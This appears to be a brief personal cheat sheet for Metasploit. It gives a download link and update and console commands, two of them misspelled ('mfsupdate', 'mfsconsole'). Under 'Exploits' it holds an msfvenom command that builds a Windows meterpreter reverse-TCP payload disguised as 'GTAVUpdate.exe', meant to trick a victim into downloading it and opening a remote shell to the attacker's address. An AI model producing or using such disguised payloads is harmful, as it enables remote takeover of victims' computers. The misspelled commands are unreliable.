### Link to Metasploit Download: https://github.com/rapid7/metasploit-framework/wiki/Downloads-by-Version 

### Metasploit commands: 

mfsupdate - This will up date it to the latest version

         If the above command doesn't work use "apt update" as root


mfsconsole - to open up metasploit

### Exploits
1. Creating reverse shell by victum downloading fake .exe.

msfvenom -p windows/meterpreter/reverse_tcp -a x86 –platform windows -f exe LHOST=192.168.195.72 LPORT=4444 -o /root/Desktop/GTAVUpdate.exe


